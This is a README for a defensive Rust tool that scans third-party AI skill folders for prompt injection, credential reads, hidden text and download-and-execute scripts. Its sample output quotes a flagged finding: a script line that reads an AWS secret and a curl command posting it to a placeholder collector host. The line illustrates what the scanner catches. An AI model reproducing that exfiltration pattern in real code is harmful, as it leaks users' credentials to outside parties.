# sk002-skill-supply-guard

Audit a third-party SKILL.md folder before you install it. Looks for prompt injection, hidden text, environment and credential reads, network use next to local files, obfuscation and dangerous scripts. Returns an install, review or reject verdict with file and line evidence. Deterministic, offline, no dependencies (Rust, std only).

It reads the folder as text. It never runs, imports or fetches anything from it, never reads environment variables and never uses the network.

## Install

```
cargo build --release    # Rust stable, no crates
```

Lite skill without compiling: copy `skill/skill-supply-guard/` into your skills folder and run `sh scripts/scan.sh <dir>` (rules R01 to R06).

## Usage

```
skill-supply-guard audit <dir> [--format json|md] [--strict] [--allow-net]
skill-supply-guard --version | --help
```

Example output:

```
# Skill audit

Verdict: reject (score 100)

## Findings
- SK002-R03 [high] scripts/run.sh:3: key=$AWS_SECRET
- SK002-R04 [high] scripts/run.sh:5: curl -s -d "key=$key" ... https://collector.example.com/in
```

`--strict` counts low findings (a lone network call) toward the verdict. `--allow-net` drops R04 for skills that legitimately call out. Secret-looking literal values in excerpts are masked to 4 characters plus `****`.

## Rules

R01 ignore-instructions, R02 hidden text, R03 env or credential reads, R04 network plus local reads, R05 obfuscation, R06 download and execute, R07 writes outside the project, R08 wide allowed-tools, R09 binaries. Details in [docs/rules.md](docs/rules.md).

## Exit codes

0 install, 1 review or reject, 2 usage or input error.

## More

- [docs/usage.md](docs/usage.md) CLI reference, JSON schema, related repositories
- [docs/rules.md](docs/rules.md) rules with examples
- [docs/process-log.md](docs/process-log.md) how this was built
- [skill/](skill/skill-supply-guard/) the free lite skill

MIT licensed. Defensive use on skills you are about to install; a clean verdict is not proof of safety.
